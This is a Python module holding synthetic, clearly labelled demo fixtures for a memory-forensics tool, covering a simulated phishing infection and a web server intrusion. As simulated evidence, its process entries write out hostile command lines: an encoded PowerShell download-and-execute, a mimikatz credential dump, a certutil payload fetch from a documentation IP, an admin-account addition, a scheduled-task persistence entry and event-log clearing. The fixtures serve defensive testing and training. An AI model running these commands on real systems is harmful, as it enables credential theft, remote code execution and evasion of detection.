"""Demo Mode synthetic JSON fixtures — strictly separated from real forensic evidence.

Every record created through this module has `is_demo = 1` and `status = 'demo'`.
It is NEVER mixed silently with real memory dump results and NEVER treated as a real dump.
"""

from __future__ import annotations

import json
from typing import Any

from backend.database import Database, utc_now_iso
from backend.security import compute_bytes_sha256, generate_investigation_id
from backend.threat_detector import build_evidence_timeline, run_threat_detection

DEMO_MALWARE_ID = "DEMO-SAMPLE-001"
DEMO_HACKER_ID = "DEMO-HACKER-002"

BUILTIN_FIXTURES: dict[str, dict[str, Any]] = {
    DEMO_MALWARE_ID: {
        "id": DEMO_MALWARE_ID,
        "fixture_name": "DEMO_win10_malware_phishing.json",
        "os_profile": "Simulated Windows 10 Pro x64 (Build 19045 — DEMO)",
        "kernel_info": "NtBuildLab: 19041.1.amd64fre.vb_release (DEMO DATA ONLY)",
        "description": "Phishing macro chain (WINWORD -> PowerShell -> masqueraded svch0st.exe) with suspicious DLL side-loading, RWX malfind hit, credential dumping tool, and C2 socket.",
        "processes": [
            {"pid": 4, "ppid": 0, "name": "System", "offset_v": "0xfa80010a2040", "threads": 148, "handles": 2150, "session_id": None, "wow64": False, "create_time": "2026-12-20 08:10:02 UTC", "image_path": None, "command_line": None, "source_plugin": "demo_fixture"},
            {"pid": 388, "ppid": 4, "name": "smss.exe", "offset_v": "0xfa80013c4040", "threads": 3, "handles": 52, "session_id": None, "wow64": False, "create_time": "2026-12-20 08:10:03 UTC", "image_path": "C:\\Windows\\System32\\smss.exe", "command_line": "\\SystemRoot\\System32\\smss.exe", "source_plugin": "demo_fixture"},
            {"pid": 524, "ppid": 388, "name": "csrss.exe", "offset_v": "0xfa80015f2b30", "threads": 11, "handles": 465, "session_id": "0", "wow64": False, "create_time": "2026-12-20 08:10:05 UTC", "image_path": "C:\\Windows\\System32\\csrss.exe", "command_line": None, "source_plugin": "demo_fixture"},
            {"pid": 604, "ppid": 388, "name": "wininit.exe", "offset_v": "0xfa800161cb30", "threads": 2, "handles": 140, "session_id": "0", "wow64": False, "create_time": "2026-12-20 08:10:06 UTC", "image_path": "C:\\Windows\\System32\\wininit.exe", "command_line": None, "source_plugin": "demo_fixture"},
            {"pid": 688, "ppid": 604, "name": "services.exe", "offset_v": "0xfa80016a8040", "threads": 9, "handles": 620, "session_id": "0", "wow64": False, "create_time": "2026-12-20 08:10:06 UTC", "image_path": "C:\\Windows\\System32\\services.exe", "command_line": None, "source_plugin": "demo_fixture"},
            {"pid": 700, "ppid": 604, "name": "lsass.exe", "offset_v": "0xfa80016b1b30", "threads": 12, "handles": 1320, "session_id": "0", "wow64": False, "create_time": "2026-12-20 08:10:07 UTC", "image_path": "C:\\Windows\\System32\\lsass.exe", "command_line": None, "source_plugin": "demo_fixture"},
            {"pid": 844, "ppid": 688, "name": "svchost.exe", "offset_v": "0xfa80017e4040", "threads": 21, "handles": 980, "session_id": "0", "wow64": False, "create_time": "2026-12-20 08:10:08 UTC", "image_path": "C:\\Windows\\System32\\svchost.exe", "command_line": "C:\\Windows\\System32\\svchost.exe -k netsvcs", "source_plugin": "demo_fixture"},
            {"pid": 2156, "ppid": 1980, "name": "explorer.exe", "offset_v": "0xfa8001c88040", "threads": 54, "handles": 2104, "session_id": "1", "wow64": False, "create_time": "2026-12-20 08:10:42 UTC", "image_path": "C:\\Windows\\explorer.exe", "command_line": "C:\\Windows\\Explorer.EXE", "source_plugin": "demo_fixture"},
            {"pid": 2890, "ppid": 2156, "name": "chrome.exe", "offset_v": "0xfa8001d12040", "threads": 38, "handles": 1450, "session_id": "1", "wow64": False, "create_time": "2026-12-20 08:12:10 UTC", "image_path": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "command_line": "\"chrome.exe\" --profile-directory=Default", "source_plugin": "demo_fixture"},
            {"pid": 3112, "ppid": 2156, "name": "WINWORD.EXE", "offset_v": "0xfa8001f09b30", "threads": 24, "handles": 890, "session_id": "1", "wow64": False, "create_time": "2026-12-20 08:15:30 UTC", "image_path": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "command_line": "\"WINWORD.EXE\" /n \"C:\\Users\\Alice\\Downloads\\Invoice_Q4.docm\"", "source_plugin": "demo_fixture"},
            {"pid": 3648, "ppid": 3112, "name": "powershell.exe", "offset_v": "0xfa8002014040", "threads": 14, "handles": 512, "session_id": "1", "wow64": False, "create_time": "2026-12-20 08:15:47 UTC", "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "command_line": "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADQAMgAnACkA", "source_plugin": "demo_fixture"},
            {"pid": 4020, "ppid": 3648, "name": "svch0st.exe", "offset_v": "0xfa80021c9b30", "threads": 6, "handles": 198, "session_id": "1", "wow64": True, "create_time": "2026-12-20 08:15:52 UTC", "image_path": "C:\\Users\\Alice\\AppData\\Local\\Temp\\svch0st.exe", "command_line": "C:\\Users\\Alice\\AppData\\Local\\Temp\\svch0st.exe --beacon", "source_plugin": "demo_fixture"},
            {"pid": 4188, "ppid": 4020, "name": "mimikatz.exe", "offset_v": "0xfa80022a1040", "threads": 4, "handles": 115, "session_id": "1", "wow64": False, "create_time": "2026-12-20 08:16:08 UTC", "image_path": "C:\\Users\\Public\\mimikatz.exe", "command_line": "mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\"", "source_plugin": "demo_fixture"},
            {"pid": 4424, "ppid": 2156, "name": "upd8x39a.exe", "offset_v": "0xfa8002385040", "threads": 3, "handles": 92, "session_id": "1", "wow64": False, "create_time": "2026-12-20 08:18:19 UTC", "image_path": "C:\\Users\\Alice\\Downloads\\upd8x39a.exe", "command_line": "C:\\Users\\Alice\\Downloads\\upd8x39a.exe -quiet", "source_plugin": "demo_fixture"},
        ],
        "network_connections": [
            {"proto": "TCPv4", "local_addr": "10.0.2.15", "local_port": 51204, "foreign_addr": "142.250.180.14", "foreign_port": 443, "state": "ESTABLISHED", "pid": 2890, "owner": "chrome.exe", "created": "2026-12-20 08:12:22 UTC", "offset_v": "0xfa80025a1110"},
            {"proto": "TCPv4", "local_addr": "10.0.2.15", "local_port": 51318, "foreign_addr": "198.51.100.42", "foreign_port": 4444, "state": "ESTABLISHED", "pid": 4020, "owner": "svch0st.exe", "created": "2026-12-20 08:15:56 UTC", "offset_v": "0xfa80025b3200"},
            {"proto": "TCPv4", "local_addr": "10.0.2.15", "local_port": 51340, "foreign_addr": "203.0.113.19", "foreign_port": 8081, "state": "ESTABLISHED", "pid": 3648, "owner": "powershell.exe", "created": "2026-12-20 08:15:50 UTC", "offset_v": "0xfa80025c0410"},
            {"proto": "TCPv4", "local_addr": "0.0.0.0", "local_port": 4445, "foreign_addr": "0.0.0.0", "foreign_port": 0, "state": "LISTENING", "pid": 4020, "owner": "svch0st.exe", "created": "2026-12-20 08:15:58 UTC", "offset_v": "0xfa80025c8990"},
            {"proto": "TCPv4", "local_addr": "0.0.0.0", "local_port": 135, "foreign_addr": "0.0.0.0", "foreign_port": 0, "state": "LISTENING", "pid": 844, "owner": "svchost.exe", "created": "2026-12-20 08:10:09 UTC", "offset_v": "0xfa80025d1020"},
        ],
        "dll_entries": [
            {"pid": 844, "process_name": "svchost.exe", "base_addr": "0x7ffa90000000", "size_bytes": 212992, "dll_name": "kernel32.dll", "dll_path": "C:\\Windows\\System32\\kernel32.dll", "load_time": "2026-12-20 08:10:08 UTC"},
            {"pid": 4020, "process_name": "svch0st.exe", "base_addr": "0x10000000", "size_bytes": 98304, "dll_name": "nethelper.dll", "dll_path": "C:\\Users\\Alice\\AppData\\Local\\Temp\\nethelper.dll", "load_time": "2026-12-20 08:15:53 UTC"},
            {"pid": 4020, "process_name": "svch0st.exe", "base_addr": "0x10040000", "size_bytes": 65536, "dll_name": "crypt_hook.dll", "dll_path": "C:\\Users\\Public\\crypt_hook.dll", "load_time": "2026-12-20 08:15:54 UTC"},
            {"pid": 4188, "process_name": "mimikatz.exe", "base_addr": "0x7ff640000000", "size_bytes": 131072, "dll_name": "vaultcli.dll", "dll_path": "C:\\Windows\\System32\\vaultcli.dll", "load_time": "2026-12-20 08:16:08 UTC"},
        ],
        "malfind_hits": [
            {
                "pid": 4020,
                "process_name": "svch0st.exe",
                "start_vpn": "0x000001c00000",
                "end_vpn": "0x000001c1ffff",
                "tag": "VadS",
                "protection": "PAGE_EXECUTE_READWRITE",
                "commit_charge": 32,
                "private_memory": 1,
                "hexdump": "4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00  MZ..............",
                "disasm": "0x1c00000: dec ebp ; pop edx ; nop",
            },
            {
                "pid": 3648,
                "process_name": "powershell.exe",
                "start_vpn": "0x000002440000",
                "end_vpn": "0x00000244ffff",
                "tag": "VadS",
                "protection": "PAGE_EXECUTE_READWRITE",
                "commit_charge": 16,
                "private_memory": 1,
                "hexdump": "fc 48 83 e4 f0 e8 c0 00 00 00 41 51 41 50 52 51  .H........AQAPRQ",
                "disasm": "0x2440000: cld ; and rsp, 0xfffffffffffffff0",
            },
        ],
    },
    DEMO_HACKER_ID: {
        "id": DEMO_HACKER_ID,
        "fixture_name": "DEMO_server_intrusion_timeline.json",
        "os_profile": "Simulated Windows Server 2019 x64 (DEMO)",
        "kernel_info": "NtBuildLab: 17763.1.amd64fre.rs5_release (DEMO DATA ONLY)",
        "description": "Web server exploitation (w3wp.exe -> cmd.exe -> whoami / net user / schtasks / certutil / event log clearing) demonstrating Hacker Activity Investigation.",
        "processes": [
            {"pid": 4, "ppid": 0, "name": "System", "threads": 112, "handles": 1800, "create_time": "2026-12-22 14:00:00 UTC", "image_path": None, "command_line": None, "source_plugin": "demo_fixture"},
            {"pid": 620, "ppid": 4, "name": "services.exe", "threads": 12, "handles": 540, "create_time": "2026-12-22 14:00:05 UTC", "image_path": "C:\\Windows\\System32\\services.exe", "command_line": None, "source_plugin": "demo_fixture"},
            {"pid": 1890, "ppid": 620, "name": "w3wp.exe", "threads": 32, "handles": 910, "create_time": "2026-12-22 14:02:10 UTC", "image_path": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "command_line": "c:\\windows\\system32\\inetsrv\\w3wp.exe -ap DefaultAppPool", "source_plugin": "demo_fixture"},
            {"pid": 4100, "ppid": 1890, "name": "cmd.exe", "threads": 2, "handles": 48, "create_time": "2026-12-22 14:11:04 UTC", "image_path": "C:\\Windows\\System32\\cmd.exe", "command_line": "cmd.exe /c whoami /all & nltest /domain_trusts", "source_plugin": "demo_fixture"},
            {"pid": 4120, "ppid": 4100, "name": "whoami.exe", "threads": 1, "handles": 31, "create_time": "2026-12-22 14:11:05 UTC", "image_path": "C:\\Windows\\System32\\whoami.exe", "command_line": "whoami /all", "source_plugin": "demo_fixture"},
            {"pid": 4160, "ppid": 4100, "name": "certutil.exe", "threads": 3, "handles": 72, "create_time": "2026-12-22 14:11:28 UTC", "image_path": "C:\\Windows\\System32\\certutil.exe", "command_line": "certutil.exe -urlcache -split -f http://203.0.113.55/stage2.exe C:\\Windows\\Temp\\s2.exe", "source_plugin": "demo_fixture"},
            {"pid": 4220, "ppid": 4100, "name": "net.exe", "threads": 1, "handles": 34, "create_time": "2026-12-22 14:12:02 UTC", "image_path": "C:\\Windows\\System32\\net.exe", "command_line": "net localgroup Administrators svc_backup /add", "source_plugin": "demo_fixture"},
            {"pid": 4280, "ppid": 4100, "name": "schtasks.exe", "threads": 2, "handles": 41, "create_time": "2026-12-22 14:12:20 UTC", "image_path": "C:\\Windows\\System32\\schtasks.exe", "command_line": "schtasks /create /tn Updater /tr C:\\Windows\\Temp\\s2.exe /sc onstart", "source_plugin": "demo_fixture"},
            {"pid": 4330, "ppid": 4100, "name": "wevtutil.exe", "threads": 1, "handles": 29, "create_time": "2026-12-22 14:13:01 UTC", "image_path": "C:\\Windows\\System32\\wevtutil.exe", "command_line": "wevtutil cl Security", "source_plugin": "demo_fixture"},
        ],
        "network_connections": [
            {"proto": "TCPv4", "local_addr": "192.0.2.10", "local_port": 443, "foreign_addr": "198.51.100.77", "foreign_port": 54992, "state": "ESTABLISHED", "pid": 1890, "owner": "w3wp.exe", "created": "2026-12-22 14:10:59 UTC"},
            {"proto": "TCPv4", "local_addr": "192.0.2.10", "local_port": 52110, "foreign_addr": "203.0.113.55", "foreign_port": 8081, "state": "ESTABLISHED", "pid": 4160, "owner": "certutil.exe", "created": "2026-12-22 14:11:29 UTC"},
            {"proto": "TCPv4", "local_addr": "192.0.2.10", "local_port": 52140, "foreign_addr": "198.51.100.88", "foreign_port": 4444, "state": "ESTABLISHED", "pid": 9999, "owner": "unknown", "created": "2026-12-22 14:12:45 UTC"},
        ],
        "dll_entries": [
            {"pid": 4160, "process_name": "certutil.exe", "base_addr": "0x7ffa80100000", "size_bytes": 65536, "dll_name": "crypt32.dll", "dll_path": "C:\\Windows\\System32\\crypt32.dll", "load_time": "2026-12-22 14:11:28 UTC"},
        ],
        "malfind_hits": [],
    },
}


def get_sample_fixture_json() -> dict[str, Any]:
    """Return a clean downloadable synthetic JSON fixture template."""
    return BUILTIN_FIXTURES[DEMO_MALWARE_ID]


def list_builtin_demo_scenarios() -> list[dict[str, Any]]:
    return [
        {
            "id": k,
            "fixture_name": v["fixture_name"],
            "os_profile": v["os_profile"],
            "description": v["description"],
            "process_count": len(v["processes"]),
            "network_count": len(v["network_connections"]),
            "dll_count": len(v["dll_entries"]),
            "malfind_count": len(v["malfind_hits"]),
        }
        for k, v in BUILTIN_FIXTURES.items()
    ]


def create_demo_from_fixture(
    db: Database,
    fixture: dict[str, Any],
    *,
    inv_id: str | None = None,
    fixture_name: str = "custom_demo_fixture.json",
) -> dict[str, Any]:
    """Persist a synthetic JSON fixture as a clearly labeled DEMO investigation."""
    target_id = inv_id or generate_investigation_id(prefix="DEMO")
    existing = db.get_investigation(target_id)
    if existing:
        # Refresh existing built-in demo with latest upgraded artifacts (malfind, dlls, cmdlines, timeline)
        db.clear_analysis_artifacts(target_id)
        db.update_investigation(
            target_id,
            {
                "os_profile": fixture.get("os_profile") or "Synthetic Demo OS Profile",
                "kernel_info": fixture.get("kernel_info") or "DEMO DATA ONLY",
                "analyzed_at": utc_now_iso(),
            },
        )
    else:
        raw_bytes = json.dumps(fixture, sort_keys=True).encode("utf-8")
        digest = compute_bytes_sha256(raw_bytes)
        db.create_investigation(
            {
                "id": target_id,
                "original_filename": fixture_name,
                "stored_filename": "DEMO_JSON_FIXTURE_VIRTUAL",
                "file_ext": ".json",
                "file_size": len(raw_bytes),
                "sha256_hash": digest,
                "header_hint": "DEMO DATA: Synthetic JSON fixture (NOT a real binary memory dump)",
                "status": "demo",
                "is_demo": True,
                "os_profile": fixture.get("os_profile") or "Synthetic Demo OS Profile",
                "kernel_info": fixture.get("kernel_info") or "DEMO DATA ONLY (no real kernel image)",
                "fixture_source": fixture_name,
                "volatility_mode": "demo_json_fixture",
                "volatility_version": "simulated",
                "integrity_status": "demo_virtual",
                "analyst_notes": fixture.get("description") or "Synthetic JSON fixture loaded via Demo Mode.",
                "limitations": [
                    "DEMO DATA ONLY — Synthetic JSON fixture stored separately from real forensic evidence.",
                    "IP addresses shown (198.51.100.x, 203.0.113.x, 192.0.2.x) are RFC 5737 documentation addresses.",
                    "Never use renamed JSON fixtures as real memory dumps; upload genuine binary .raw/.mem/.dmp images for real Volatility 3 analysis.",
                ],
                "analyzed_at": utc_now_iso(),
            }
        )

    procs = fixture.get("processes", [])
    nets = fixture.get("network_connections", [])
    dlls = fixture.get("dll_entries", [])
    malfind = fixture.get("malfind_hits", [])

    db.insert_processes(target_id, procs)
    db.insert_network_connections(target_id, nets)
    db.insert_dll_entries(target_id, dlls)
    db.insert_malfind_hits(target_id, malfind)

    db.insert_plugin_runs(
        target_id,
        [
            {"plugin_name": "windows.info.Info (DEMO)", "status": "success", "row_count": 1, "duration_ms": 0, "error_message": "Simulated JSON fixture metadata."},
            {"plugin_name": "windows.pslist.PsList (DEMO)", "status": "success", "row_count": len(procs), "duration_ms": 0, "error_message": "Simulated JSON fixture data."},
            {"plugin_name": "windows.pstree.PsTree (DEMO)", "status": "success", "row_count": len(procs), "duration_ms": 0, "error_message": "Simulated JSON fixture data."},
            {"plugin_name": "windows.netscan.NetScan (DEMO)", "status": "success", "row_count": len(nets), "duration_ms": 0, "error_message": "Simulated JSON fixture data."},
            {"plugin_name": "windows.cmdline.CmdLine (DEMO)", "status": "success", "row_count": sum(1 for p in procs if p.get("command_line")), "duration_ms": 0, "error_message": "Simulated JSON fixture data."},
            {"plugin_name": "windows.dlllist.DllList (DEMO)", "status": "success", "row_count": len(dlls), "duration_ms": 0, "error_message": "Simulated JSON fixture data."},
            {"plugin_name": "windows.malfind.Malfind (DEMO)", "status": "success", "row_count": len(malfind), "duration_ms": 0, "error_message": "Simulated JSON fixture data."},
        ],
    )

    findings = run_threat_detection(procs, nets, dlls, malfind)
    db.insert_findings(target_id, findings)
    timeline = build_evidence_timeline(procs, nets, dlls, findings)
    db.insert_timeline_events(target_id, timeline)

    return db.get_investigation(target_id)  # type: ignore[return-value]


def seed_demo_investigation(db: Database, scenario_id: str = DEMO_MALWARE_ID) -> dict[str, Any]:
    """Seed one of the built-in synthetic Demo Mode scenarios."""
    if scenario_id not in BUILTIN_FIXTURES:
        scenario_id = DEMO_MALWARE_ID
    fx = BUILTIN_FIXTURES[scenario_id]
    return create_demo_from_fixture(
        db, fx, inv_id=fx["id"], fixture_name=fx["fixture_name"]
    )
